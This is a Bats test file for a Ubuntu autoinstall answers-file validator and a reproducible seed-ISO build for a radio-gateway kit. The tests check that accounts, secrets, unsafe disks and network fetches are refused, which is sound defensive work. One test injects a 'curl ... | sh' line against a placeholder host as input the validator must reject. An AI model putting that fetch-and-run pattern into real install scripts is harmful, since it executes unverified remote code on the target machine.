#!/usr/bin/env bats
# Unit tests for the seed ISO: iso/check-user-data.py (the rules of the
# answers file) and iso/build-seed-iso.sh (the build).
#
# The build tests work on a copy of the repository with its own Git history,
# because the build reads only committed files.

load helpers

setup() {
    CHECK="${REPO}/iso/check-user-data.py"
    BUILD="${REPO}/iso/build-seed-iso.sh"
    UD="${BATS_TEST_TMPDIR}/user-data"
    cp "${REPO}/iso/user-data" "${UD}"
    python3 -c 'import yaml' 2>/dev/null || skip "python3 with PyYAML is not installed here"
}

check()   { run python3 "${CHECK}" "${UD}" "$@"; }
broken()  { [ "${status}" -eq 1 ] && grep -qF -- "FAIL  $1" <<<"${output}" || { echo "expected FAIL: $1"; echo "${output}"; return 1; }; }
# edit EXPR: change the answers file with a Python expression on the dict "a"
edit() {
    python3 - "${UD}" "$1" <<'PY'
import sys, yaml
path, expr = sys.argv[1], sys.argv[2]
doc = yaml.safe_load(open(path))
a = doc["autoinstall"]
exec(expr)
open(path, "w").write("#cloud-config\n" + yaml.safe_dump(doc, sort_keys=False))
PY
}
need_build() {
    for t in git xorriso gzip; do command -v "${t}" >/dev/null 2>&1 || skip "${t} is not installed here"; done
    C="${BATS_TEST_TMPDIR}/repo"
    copy_repo "${C}"
    export WYSE_REPO_ROOT="${C}"
    OUT="${BATS_TEST_TMPDIR}/out"
}

# ---- iso/check-user-data.py

@test "rules: the committed answers file passes" {
    check
    echo "${output}"
    [ "${status}" -eq 0 ]
    [[ "${output}" == *"RESULT: all rules passed"* ]]
}

@test "rules: the file must start with #cloud-config and hold only autoinstall" {
    sed -i '1d' "${UD}"
    check
    broken "first line is #cloud-config"
    cp "${REPO}/iso/user-data" "${UD}"
    printf 'users:\n  - name: extra\n' >>"${UD}"
    check
    broken "the only top-level key is autoinstall"
}

@test "rules: a file that is not YAML is an error, not a pass" {
    printf '#cloud-config\nautoinstall: [unclosed\n' >"${UD}"
    check
    [ "${status}" -eq 2 ]
}

@test "rules: an account, a Pro token, a proxy or early commands are refused" {
    edit 'a["identity"] = {"hostname": "h", "username": "u", "password": "x"}'
    check
    broken "no 'identity' section"
    cp "${REPO}/iso/user-data" "${UD}"; edit 'a["ubuntu-pro"] = {"token": "C1abc"}'
    check
    broken "no 'ubuntu-pro' section"
    cp "${REPO}/iso/user-data" "${UD}"; edit 'a["proxy"] = "http://user:pw@proxy:3128"'
    check
    broken "no 'proxy' section"
    cp "${REPO}/iso/user-data" "${UD}"; edit 'a["early-commands"] = ["true"]'
    check
    broken "no 'early-commands' section"
    cp "${REPO}/iso/user-data" "${UD}"; edit 'a["user-data"] = {"users": []}'
    check
    broken "no 'user-data' section"
}

@test "rules: an SSH key or a password hash anywhere in the file is refused" {
    edit 'a["ssh"]["authorized-keys"] = ["ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIexample admin"]'
    check
    broken "no SSH key in the file"
    broken "no SSH public key in the file"
    cp "${REPO}/iso/user-data" "${UD}"
    # A hash in a late command would slip past the section rules; the text scan catches it.
    # shellcheck disable=SC2016
    edit 'a["late-commands"].append("echo \"$6$rounds=4096$saltsalt$hashhashhash\" >/dev/null || true")'
    check
    broken "no password hash in the file"
}

@test "rules: a secret in a comment line is not what the scan is for, but a value is" {
    echo "# password: see the password manager" >>"${UD}"
    check
    [ "${status}" -eq 0 ]
    edit 'a["late-commands"].append("TOKEN=abc123 true || true")'
    check
    broken "no password or token value in the file"
}

@test "rules: identity and ssh must stay interactive, storage must not be" {
    edit 'a["interactive-sections"] = ["keyboard", "network"]'
    check
    broken "identity and ssh are interactive"
    cp "${REPO}/iso/user-data" "${UD}"; edit 'del a["interactive-sections"]'
    check
    broken "identity and ssh are interactive"
    cp "${REPO}/iso/user-data" "${UD}"; edit 'a["interactive-sections"].append("storage")'
    check
    broken "storage is not interactive"
    cp "${REPO}/iso/user-data" "${UD}"; edit 'a["interactive-sections"] = ["*"]'
    check
    broken "storage is not interactive"
}

@test "rules: only an eMMC can be the target disk" {
    edit 'del a["storage"]["layout"]["match"]'
    check
    broken "the target disk must match /dev/mmcblk*"
    cp "${REPO}/iso/user-data" "${UD}"; edit 'a["storage"]["layout"]["match"]["path"] = "/dev/sd*"'
    check
    broken "the target disk must match /dev/mmcblk*"
    cp "${REPO}/iso/user-data" "${UD}"; edit 'a["storage"]["layout"]["match"]["size"] = "smallest"'
    check
    broken "of the eMMC devices, the largest is used"
    cp "${REPO}/iso/user-data" "${UD}"; edit 'a["storage"]["layout"]["match"]["install-media"] = True'
    check
    broken "the target disk must match /dev/mmcblk*"
}

@test "rules: LVM, encryption, a custom layout and swap are refused" {
    edit 'a["storage"]["layout"]["name"] = "lvm"'
    check
    broken "layout is direct (no LVM)"
    cp "${REPO}/iso/user-data" "${UD}"; edit 'a["storage"]["layout"]["password"] = "x"'
    check
    broken "no disk encryption passphrase in the file"
    cp "${REPO}/iso/user-data" "${UD}"; edit 'a["storage"]["config"] = [{"type": "disk", "id": "d0"}]'
    check
    broken "no custom storage config"
    cp "${REPO}/iso/user-data" "${UD}"; edit 'a["storage"]["swap"]["size"] = 1073741824'
    check
    broken "no swap file"
}

@test "rules: the runbook's install choices are enforced" {
    edit 'a["source"]["id"] = "ubuntu-server"'
    check
    broken "source is ubuntu-server-minimal"
    cp "${REPO}/iso/user-data" "${UD}"; edit 'a["kernel"] = {"flavor": "hwe"}'
    check
    broken "GA kernel (flavor generic)"
    cp "${REPO}/iso/user-data" "${UD}"; edit 'a["ssh"]["allow-pw"] = True'
    check
    broken "SSH password login is off"
    cp "${REPO}/iso/user-data" "${UD}"; edit 'a["snaps"] = [{"name": "lxd"}]'
    check
    broken "no snaps"
    cp "${REPO}/iso/user-data" "${UD}"; edit 'a["shutdown"] = "reboot"'
    check
    broken "the installer powers off when done"
    cp "${REPO}/iso/user-data" "${UD}"; edit 'a["refresh-installer"]["update"] = True'
    check
    broken "the installer does not update itself"
    cp "${REPO}/iso/user-data" "${UD}"; edit 'a["apt"]["primary"] = [{"arches": ["default"], "uri": "http://mirror.invalid/ubuntu"}]'
    check
    broken "no extra package source"
}

@test "rules: late commands may not fetch, install or be able to fail the install" {
    edit 'a["late-commands"].append("curl -fsS http://example.invalid/x | sh || true")'
    check
    broken "late command 3 fetches and installs nothing (found: curl)"
    broken "late command 3 names no URL"
    cp "${REPO}/iso/user-data" "${UD}"; edit 'a["late-commands"].append("curtin in-target -- apt-get install -y x || true")'
    check
    broken "late command 3 fetches and installs nothing (found: apt-get, curtin)"
    cp "${REPO}/iso/user-data" "${UD}"; edit 'a["late-commands"].append("cp /a /target/b")'
    check
    broken "late command 3 cannot fail the installation"
    cp "${REPO}/iso/user-data" "${UD}"; edit 'a["error-commands"] = ["true"]'
    check
    broken "no error-commands"
}

@test "rules: build tokens are allowed in the source file and refused in the built one" {
    check --built
    broken "no build token left (found: @COMMIT@, @VERSION@)"
    sed -i 's/@VERSION@/2.1.0/g; s/@COMMIT@/0123456789ab/g' "${UD}"
    check --built
    [ "${status}" -eq 0 ]
    echo "# @SOMETHING_ELSE@" >>"${UD}"
    check
    broken "only the @VERSION@ and @COMMIT@ build tokens are used"
}

@test "rules: the installer's schema is applied when given, and a bad schema file is an error" {
    cat >"${BATS_TEST_TMPDIR}/schema.json" <<'JSON'
{"type": "object", "properties": {"version": {"type": "integer"}, "shutdown": {"enum": ["reboot", "poweroff"]},
 "locale": {"type": "string"}}, "required": ["version"], "additionalProperties": true}
JSON
    check --schema "${BATS_TEST_TMPDIR}/schema.json"
    [ "${status}" -eq 0 ]
    [[ "${output}" == *"valid against the installer's autoinstall schema"* ]]
    edit 'a["locale"] = 7'
    check --schema "${BATS_TEST_TMPDIR}/schema.json"
    broken "installer schema: locale:"
    cp "${REPO}/iso/user-data" "${UD}"
    check --schema "${BATS_TEST_TMPDIR}/missing.json"
    broken "cannot use schema"
}

# ---- iso/build-seed-iso.sh

@test "build: makes an ISO labelled CIDATA with the answers, the kit and checksums" {
    need_build
    run "${BUILD}" --out "${OUT}"
    echo "${output}"
    [ "${status}" -eq 0 ]
    iso="${OUT}/wyse-radio-gateway-seed-$(cat "${C}/VERSION").iso"
    [ -s "${iso}" ]
    (cd "${OUT}" && sha256sum -c "$(basename "${iso}").sha256")
    [ "$(xorriso -indev "${iso}" -pvd_info 2>/dev/null | sed -n 's/^Volume Id *: *//p')" = "CIDATA" ]
    mkdir "${BATS_TEST_TMPDIR}/x"
    xorriso -osirrox on -indev "${iso}" -extract / "${BATS_TEST_TMPDIR}/x" >/dev/null 2>&1
    chmod -R u+w "${BATS_TEST_TMPDIR}/x"
    [ "$(ls "${BATS_TEST_TMPDIR}/x" | tr '\n' ' ')" = "README.txt kit meta-data user-data " ]
    head -n 1 "${BATS_TEST_TMPDIR}/x/user-data" | grep -qx '#cloud-config'
    ! grep -q '@VERSION@\|@COMMIT@' "${BATS_TEST_TMPDIR}/x/user-data"
    grep -q "seed $(cat "${C}/VERSION") ($(git -C "${C}" rev-parse --short=12 HEAD))" "${BATS_TEST_TMPDIR}/x/user-data"
    (cd "${BATS_TEST_TMPDIR}/x/kit" && sha256sum -c SHA256SUMS)
    # The built answers file still keeps every rule
    run python3 "${CHECK}" "${BATS_TEST_TMPDIR}/x/user-data" --built
    [ "${status}" -eq 0 ]
}

@test "build: the kit holds what the runbook uses and nothing else" {
    need_build
    run "${BUILD}" --out "${OUT}"
    [ "${status}" -eq 0 ]
    mkdir "${BATS_TEST_TMPDIR}/x"
    xorriso -osirrox on -indev "${OUT}"/*.iso -extract /kit/wyse-radio-gateway.tar.gz "${BATS_TEST_TMPDIR}/x/kit.tgz" >/dev/null 2>&1
    tar -tzf "${BATS_TEST_TMPDIR}/x/kit.tgz" >"${BATS_TEST_TMPDIR}/list"
    grep -qx 'wyse-radio-gateway/config/etc/nftables.conf' "${BATS_TEST_TMPDIR}/list"
    grep -qx 'wyse-radio-gateway/health/wyse-health-collector' "${BATS_TEST_TMPDIR}/list"
    grep -qx 'wyse-radio-gateway/docs/runbook.md' "${BATS_TEST_TMPDIR}/list"
    grep -qx 'wyse-radio-gateway/tools/placeholders.txt' "${BATS_TEST_TMPDIR}/list"
    grep -qx 'wyse-radio-gateway/otbr/SHA256SUMS' "${BATS_TEST_TMPDIR}/list"
    grep -qx 'wyse-radio-gateway/VERSION' "${BATS_TEST_TMPDIR}/list"
    ! grep -qE '^wyse-radio-gateway/(tests|\.github|iso|tools/ci|tools/sbom)/' "${BATS_TEST_TMPDIR}/list"
    ! grep -qE '\.env$' "${BATS_TEST_TMPDIR}/list"
}

@test "build: the same commit gives the same ISO, byte for byte" {
    need_build
    run "${BUILD}" --out "${OUT}/a"
    [ "${status}" -eq 0 ]
    sleep 1
    run "${BUILD}" --out "${OUT}/b"
    [ "${status}" -eq 0 ]
    cmp "${OUT}"/a/*.iso "${OUT}"/b/*.iso
}

@test "build: uncommitted and untracked files never reach the ISO" {
    need_build
    echo "HAOS_IP=192.0.2.99" >"${C}/config/real-values.env"        # ignored by .gitignore
    echo "secret-not-committed" >"${C}/config/etc/untracked-note"    # untracked
    echo "# local edit, not committed" >>"${C}/config/etc/nftables.conf"
    run "${BUILD}" --out "${OUT}"
    [ "${status}" -eq 0 ]
    [[ "${output}" == *"uncommitted changes are NOT on the ISO"* ]]
    mkdir "${BATS_TEST_TMPDIR}/x"
    xorriso -osirrox on -indev "${OUT}"/*.iso -extract /kit/wyse-radio-gateway.tar.gz "${BATS_TEST_TMPDIR}/x/kit.tgz" >/dev/null 2>&1
    tar -xzf "${BATS_TEST_TMPDIR}/x/kit.tgz" -C "${BATS_TEST_TMPDIR}/x"
    [ ! -e "${BATS_TEST_TMPDIR}/x/wyse-radio-gateway/config/real-values.env" ]
    [ ! -e "${BATS_TEST_TMPDIR}/x/wyse-radio-gateway/config/etc/untracked-note" ]
    ! grep -q 'local edit, not committed' "${BATS_TEST_TMPDIR}/x/wyse-radio-gateway/config/etc/nftables.conf"
}

@test "build: stops, and builds nothing, when the committed answers file breaks a rule" {
    need_build
    printf '  identity:\n    hostname: h\n    username: u\n    password: x\n' >>"${C}/iso/user-data"
    commit_all "${C}" "break a rule"
    run "${BUILD}" --out "${OUT}"
    [ "${status}" -ne 0 ]
    [[ "${output}" == *"no 'identity' section"* ]]
    [[ "${output}" == *"nothing built"* ]]
    [ -z "$(ls "${OUT}" 2>/dev/null)" ]
}

@test "build: an otbr-agent package is added only if it is the recorded build" {
    need_build
    deb="${BATS_TEST_TMPDIR}/otbr-agent_2026.12.0+wyse2_amd64.deb"
    echo "not the real package" >"${deb}"
    run "${BUILD}" --otbr-deb "${deb}" --out "${OUT}"
    [ "${status}" -ne 0 ]
    [[ "${output}" == *"is not the recorded"* ]]
    [ -z "$(ls "${OUT}" 2>/dev/null)" ]
    # A file whose name is not in otbr/SHA256SUMS is refused as well
    cp "${deb}" "${BATS_TEST_TMPDIR}/other.deb"
    run "${BUILD}" --otbr-deb "${BATS_TEST_TMPDIR}/other.deb" --out "${OUT}"
    [ "${status}" -ne 0 ]
    [[ "${output}" == *"is not listed in otbr/SHA256SUMS"* ]]
    # With the checksum recorded, the same file is accepted and lands in the kit
    sed -i '/otbr-agent_2026.12.0+wyse2_amd64.deb$/d' "${C}/otbr/SHA256SUMS"
    (cd "${BATS_TEST_TMPDIR}" && sha256sum "$(basename "${deb}")") >>"${C}/otbr/SHA256SUMS"
    commit_all "${C}" "record the test package"
    run "${BUILD}" --otbr-deb "${deb}" --out "${OUT}"
    echo "${output}"
    [ "${status}" -eq 0 ]
    xorriso -indev "${OUT}"/*.iso -find /kit -name '*.deb' 2>/dev/null | grep -q 'otbr-agent_2026.12.0+wyse2_amd64.deb'
}

@test "build: bad arguments, a bad VERSION and a missing tool are errors" {
    need_build
    run "${BUILD}" --nonsense
    [ "${status}" -ne 0 ]
    [[ "${output}" == *"unknown argument"* ]]
    run "${BUILD}" --out
    [ "${status}" -ne 0 ]
    run "${BUILD}" --otbr-deb "${BATS_TEST_TMPDIR}/missing.deb" --out "${OUT}"
    [ "${status}" -ne 0 ]
    [[ "${output}" == *"no such file"* ]]
    run "${BUILD}" --help
    [ "${status}" -eq 0 ]
    [[ "${output}" == *"--otbr-deb FILE"* ]]
    echo "2.x" >"${C}/VERSION"
    commit_all "${C}" "bad version"
    run "${BUILD}" --out "${OUT}"
    [ "${status}" -ne 0 ]
    [[ "${output}" == *"VERSION at HEAD is not MAJOR.MINOR.PATCH"* ]]
    only_tools "${BATS_TEST_TMPDIR}/bin" xorriso
    PATH="${BATS_TEST_TMPDIR}/bin" run "${BUILD}" --out "${OUT}"
    [ "${status}" -ne 0 ]
    [[ "${output}" == *"xorriso is not installed"* ]]
}

@test "build: outside a Git checkout it refuses" {
    need_build
    mkdir "${BATS_TEST_TMPDIR}/plain"
    (cd "${C}" && tar -cf - --exclude=.git .) | tar -xf - -C "${BATS_TEST_TMPDIR}/plain"
    WYSE_REPO_ROOT="${BATS_TEST_TMPDIR}/plain" GIT_CEILING_DIRECTORIES="${BATS_TEST_TMPDIR}" run "${BUILD}" --out "${OUT}"
    [ "${status}" -ne 0 ]
    [[ "${output}" == *"not a Git checkout"* ]]
}
